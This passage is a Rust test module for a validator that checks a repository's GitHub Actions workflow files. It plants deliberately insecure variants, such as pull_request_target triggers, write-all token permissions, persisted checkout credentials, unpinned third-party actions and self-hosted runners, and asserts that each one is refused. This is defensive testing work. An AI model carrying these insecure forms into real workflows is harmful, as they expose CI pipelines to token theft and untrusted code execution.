            WINDOWS_GOOD.replace("  pull_request:\n", "  pull_request_target:\n"),
            WINDOWS_GOOD.replace("jobs:\n  windows:\n", "jobs:\n  windows:\n    uses: org/r/.github/workflows/x.yml@11d5960a326750d5838078e36cf38b85af677262\n"),
        ];
        for text in planted_forms {
            assert_ne!(text, WINDOWS_GOOD, "a form was not planted");
            let got = refusals("windows.yml", &text);
            assert!(!got.is_empty(), "admitted, and should not be:\n{text}");
            assert!(
                got.iter().all(|r| r.contains("windows.yml")
                    || r.starts_with("`on.")
                    || r.starts_with("`jobs.windows.uses`")
                    || r.contains("is not a job key")),
                "a refusal that does not say why:\n{text}\n{got:?}"
            );
        }
        assert!(pinned("actions/checkout@11d5960a326750d5838078e36cf38b85af677262"));
        assert!(pinned("github/codeql-action/init@11d5960a326750d5838078e36cf38b85af677262"));
    }

    /// The suite workflow this repository carries.
    const SUITE_TEXT: &str = include_str!("../../.github/workflows/suite.yml");

    /// **The suite workflow is admitted, by its name and beside the other four**, and the same
    /// file under any other name is refused, on its trigger and on its matrix.
    #[test]
    fn the_suite_workflow_passes_under_its_own_name() {
        assert_eq!(refusals("suite.yml", SUITE_TEXT), Vec::<String>::new());
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("lint.yml"), include_str!("../../.github/workflows/lint.yml")).unwrap();
        std::fs::write(dir.path().join("release.yml"), GOOD).unwrap();
        std::fs::write(dir.path().join("signoff.yml"), SIGNOFF_TEXT).unwrap();
        std::fs::write(dir.path().join("windows.yml"), WINDOWS_TEXT).unwrap();
        std::fs::write(dir.path().join("suite.yml"), SUITE_TEXT).unwrap();
        assert_eq!(check_dir(dir.path()), Vec::<(String, String)>::new());
        for name in ["suite.yaml", "Suite.yml", "tests.yml", "lint.yml", "windows.yml"] {
            let got = planted(name, SUITE_TEXT);
            assert!(
                got.iter().any(|(_, why)| why.contains("on.pull_request") || why.contains("strategy")),
                "{name} admitted: {got:?}"
            );
            assert!(
                got.iter().any(|(_, why)| why.starts_with("`jobs.shard.strategy`") || why.starts_with("`jobs.suite.if`")),
                "{name} admitted a matrix or a job `if`: {got:?}"
            );
        }
    }

    /// **Planted: `suite.yml` doing more than bounded shards of the named actions** — each form
    /// on the file this repository carries, each refused for a reason that names the file or
    /// the key.
    #[test]
    fn suite_yml_is_bounded_shards_of_the_named_actions() {
        let matrix = "        shard: [0, 1, 2, 3, 4, 5]\n";
        let checkout_ref = "          ref: ${{ github.event.pull_request.head.sha }}\n";
        let planted_forms = [
            // The matrix: computed, widened, reordered, gapped, past the ceiling, empty.
            SUITE_TEXT.replace(matrix, "        shard: ${{ fromJSON(needs.build.outputs.shards) }}\n"),
            SUITE_TEXT.replace(matrix, "        shard: [1, 2, 3, 4, 5, 6]\n"),
            SUITE_TEXT.replace(matrix, "        shard: [0, 2, 3]\n"),
            SUITE_TEXT.replace(matrix, "        shard: [0, 1, 2, 3, 4, 5, 6, 7, 8]\n"),
            SUITE_TEXT.replace(matrix, "        shard: []\n"),
            SUITE_TEXT.replace(matrix, "        shard: ['0', '1']\n"),
            SUITE_TEXT.replace(matrix, &format!("{matrix}        os: [a, b]\n")),
            SUITE_TEXT.replace(matrix, &format!("{matrix}        include:\n          - shard: 6\n")),
            SUITE_TEXT.replace("      fail-fast: false\n", ""),
            SUITE_TEXT.replace("      fail-fast: false\n", "      fail-fast: true\n"),
            SUITE_TEXT.replace("      fail-fast: false\n", "      fail-fast: false\n      max-parallel: 2\n"),
            // The `if`: anything but after a red, not after a cancel.
            SUITE_TEXT.replace("    if: ${{ !cancelled() }}\n", "    if: always()\n"),
            SUITE_TEXT.replace("    if: ${{ !cancelled() }}\n", "    if: ${{ github.actor == 'x' }}\n"),
            // The minutes: none, or past the ceiling.
            SUITE_TEXT.replace("    timeout-minutes: 45\n", ""),
            SUITE_TEXT.replace("    timeout-minutes: 45\n", "    timeout-minutes: 61\n"),
            // The token: written to, at the top or by a job.
            SUITE_TEXT.replacen("permissions:\n  contents: read\n", "permissions:\n  contents: write\n", 1),
            SUITE_TEXT.replacen("permissions:\n  contents: read\n", "", 1),
            SUITE_TEXT.replacen("    permissions:\n      contents: read\n", "    permissions:\n      pull-requests: write\n", 1),
            // The checkout: keeping credentials, or not the pull request's own head.
            SUITE_TEXT.replacen("          persist-credentials: false\n", "          persist-credentials: true\n", 1),
            SUITE_TEXT.replacen(checkout_ref, "", 1),
            SUITE_TEXT.replacen(checkout_ref, "          ref: ${{ github.event.pull_request.head.ref }}\n", 1),
            // The actions: another one, a tag, or a named one at another commit.
            SUITE_TEXT.replacen(GATE_UPLOAD, "actions/upload-artifact@v7", 1),
            SUITE_TEXT.replacen(GATE_CACHE_RESTORE, "actions/cache/restore@0123456789abcdef0123456789abcdef01234567", 1),
            SUITE_TEXT.replacen(GATE_DOWNLOAD, "dawidd6/action-download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333", 1),
            // The runner, the trigger.
            SUITE_TEXT.replacen("runs-on: ubuntu-latest", "runs-on: ubuntu-latest-64-cores", 1),
            SUITE_TEXT.replace("    branches: [main]\n", "    branches: [main, dev]\n"),
        ];
        for text in planted_forms {
            assert_ne!(text, SUITE_TEXT, "a form was not planted");
            let got = refusals("suite.yml", &text);
            assert!(!got.is_empty(), "admitted, and should not be:\n{text}");
            assert!(
                got.iter().all(|r| r.contains("suite.yml") || r.starts_with("`on.") || r.contains("runs-on")),
                "a refusal that does not say why:\n{got:?}"
            );
        }
    }

    /// **Planted: a matrix or a job `if` in another of the gate's files**, in the form
    /// `suite.yml` is admitted with: neither is a job key there (`mac-build.yml`'s one matrix
    /// is held by its own cases).
    #[test]
    fn a_matrix_and_a_job_if_are_admitted_in_suite_yml_alone_of_the_gates_files() {
        let strategy = "    strategy:\n      fail-fast: false\n      matrix:\n        shard: [0, 1]\n";
        let lint = LINT_GOOD.replace("    runs-on: ubuntu-latest\n", &format!("    runs-on: ubuntu-latest\n{strategy}"));
        let windows = WINDOWS_GOOD.replace("    timeout-minutes: 120\n", &format!("    timeout-minutes: 120\n{strategy}"));
        let lint_if = LINT_GOOD.replace("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    if: ${{ !cancelled() }}\n");
        for (file, text) in [("lint.yml", &lint), ("windows.yml", &windows), ("lint.yml", &lint_if)] {
            let got = refusals(file, text);
            assert!(
                got.iter().any(|r| r.contains("is not a job key")),
                "{file} admitted a key only suite.yml has: {got:?}"
            );
        }
    }

    /// **Planted: an action in `lint.yml` or `windows.yml` that the gate does not name** — the
    /// cache by tag or at another commit, the artifact actions `suite.yml` alone uses, a third
    /// party's — each refused naming the file; the files this repository carries pass.
    #[test]
    fn the_gate_files_use_only_the_actions_named() {
        let lint = include_str!("../../.github/workflows/lint.yml");
        assert_eq!(refusals("lint.yml", lint), Vec::<String>::new());
        for file in ["lint.yml", "windows.yml"] {
            let text = if file == "lint.yml" { lint } else { WINDOWS_TEXT };
            for planted in [
                text.replacen(GATE_CACHE_RESTORE, "actions/cache/restore@v6", 1),
                text.replacen(GATE_CACHE_SAVE, "actions/cache/save@0123456789abcdef0123456789abcdef01234567", 1),
                text.replacen(GATE_CACHE_RESTORE, GATE_UPLOAD, 1),
                text.replacen(GATE_CACHE_SAVE, GATE_DOWNLOAD, 1),
                text.replacen(GATE_CACHE_RESTORE, "Swatinem/rust-cache@55cc8345863c7cc4c66a329aec7e433d2d1c52a9", 1),
                text.replacen(GATE_CHECKOUT, "actions/checkout@0123456789abcdef0123456789abcdef01234567", 1),
            ] {
                assert_ne!(planted, text, "a form was not planted in {file}");
                let got = refusals(file, &planted);
                assert!(
                    got.iter().any(|r| r.contains(file) && r.contains("the actions here are")),
                    "{file} admitted an action it does not name: {got:?}"
                );
            }
        }
        // Whatever else a file holds, the release workflow is not held to the gate's list.
        assert_eq!(gate_actions("release.yml"), None);
    }

    /// The macOS build this repository carries.
    const MAC_TEXT: &str = include_str!("../../.github/workflows/mac-build.yml");

    /// **The macOS build is admitted, by its name**, and the same file under any other name is
    /// refused, on its trigger, its matrix and its runner.
    #[test]
    fn the_mac_build_passes_under_its_own_name() {
        assert_eq!(refusals("mac-build.yml", MAC_TEXT), Vec::<String>::new());
        for name in ["mac-build.yaml", "Mac-build.yml", "mac.yml", "lint.yml", "windows.yml", "suite.yml", "release.yml"] {
            let got = refusals(name, MAC_TEXT);
            for what in ["`on`", ".strategy`", ".runs-on`"] {
                assert!(got.iter().any(|r| r.contains(what)), "{name} not refused on {what}: {got:?}");
            }
        }
    }

    /// **Planted: `mac-build.yml` doing more than one hand-started, bounded, read-only build on
    /// its two runners** — each form refused, for a reason that names the key it is about.
    #[test]
    fn mac_build_yml_is_started_by_hand_on_its_two_runners() {
        let legs = "          - arch: aarch64\n            runner: macos-15\n          - arch: x86_64\n            runner: macos-15-intel\n";
        let on = "on:\n  workflow_dispatch:\n";
        let top = "\npermissions:\n  contents: read\n\nconcurrency:";
        let job = "    permissions:\n      contents: read\n    env:";
        let checkout = "actions/checkout@11d5960a326750d5838078e36cf38b85af677262";
        for (from, to, why) in [
            // The trigger.
            (on, "on:\n  workflow_dispatch:\n  push:\n", "`on`"),
            (on, "on:\n  workflow_dispatch:\n  push:\n    branches: [main]\n", "`on`"),
            (on, "on:\n  workflow_dispatch:\n  push:\n    tags: [v*]\n", "`on`"),
            (on, "on:\n  push:\n    tags: [v*]\n", "`on`"),
            (on, "on:\n  workflow_dispatch:\n  pull_request:\n", "`on`"),
            (on, "on:\n  pull_request:\n", "`on`"),
            (on, "on:\n  workflow_dispatch:\n  schedule:\n    - cron: '0 0 * * *'\n", "`on`"),
            (on, "on:\n  workflow_dispatch:\n    inputs:\n      ref: {type: string}\n", "`on`"),
            (on, "on: workflow_dispatch\n", "`on`"),
            (on, "on: [workflow_dispatch]\n", "`on`"),
            // The token.
            (top, "\npermissions:\n  contents: write\n\nconcurrency:", "`permissions`"),
            (top, "\npermissions:\n  contents: read\n  packages: write\n\nconcurrency:", "`permissions`"),
            (top, "\npermissions: write-all\n\nconcurrency:", "`permissions`"),
            (top, "\npermissions: {}\n\nconcurrency:", "`permissions`"),
            (top, "\nconcurrency:", "`permissions`"),
            (job, "    permissions:\n      contents: write\n    env:", ".permissions`"),
            (job, "    permissions:\n      contents: read\n      id-token: write\n    env:", ".permissions`"),
            // The runners and the matrix.
            ("runner: macos-15\n", "runner: macos-15-xlarge\n", ".strategy`"),
            ("runner: macos-15\n", "runner: macos-latest\n", ".strategy`"),
            ("runner: macos-15-intel", "runner: self-hosted", ".strategy`"),
            ("runner: macos-15-intel", "runner: ubuntu-latest", ".strategy`"),
            (legs, "          - arch: aarch64\n            runner: macos-15\n", ".strategy`"),
            ("            runner: macos-15-intel\n", "            runner: macos-15-intel\n          - arch: x\n            runner: macos-26\n", ".strategy`"),
            ("        include:\n", "        os: [a, b]\n        include:\n", ".strategy`"),
            ("            runner: macos-15-intel\n", "            runner: macos-15-intel\n            extra: x\n", ".strategy`"),
            ("fail-fast: false", "fail-fast: true", ".strategy`"),
            ("      fail-fast: false\n", "      fail-fast: false\n      max-parallel: 1\n", ".strategy`"),
            ("runs-on: ${{ matrix.runner }}", "runs-on: macos-15", ".runs-on`"),
            ("runs-on: ${{ matrix.runner }}", "runs-on: ubuntu-latest", ".runs-on`"),
            ("runs-on: ${{ matrix.runner }}", "runs-on: [self-hosted, macos]", ".runs-on`"),
            // The bound, the job and the actions.
            ("    timeout-minutes: 120\n", "", ".timeout-minutes`"),
            ("timeout-minutes: 120", "timeout-minutes: 121", ".timeout-minutes`"),
            ("    timeout-minutes: 120\n", "    timeout-minutes: 120\n    if: always()\n", ".if`"),
            ("jobs:\n", "jobs:\n  second:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n", "has 2 jobs"),
            (checkout, "actions/checkout@v4", ".uses`"),
            (checkout, "actions/cache/save@55cc8345863c7cc4c66a329aec7e433d2d1c52a9", ".uses`"),
        ] {
            let text = MAC_TEXT.replacen(from, to, 1);
            assert_ne!(text, MAC_TEXT, "a form was not planted: {to:?}");
            let got = refusals("mac-build.yml", &text);
            assert!(got.iter().any(|r| r.contains(why)), "not refused on {why}: {to:?}\n{got:?}");
        }
    }
}
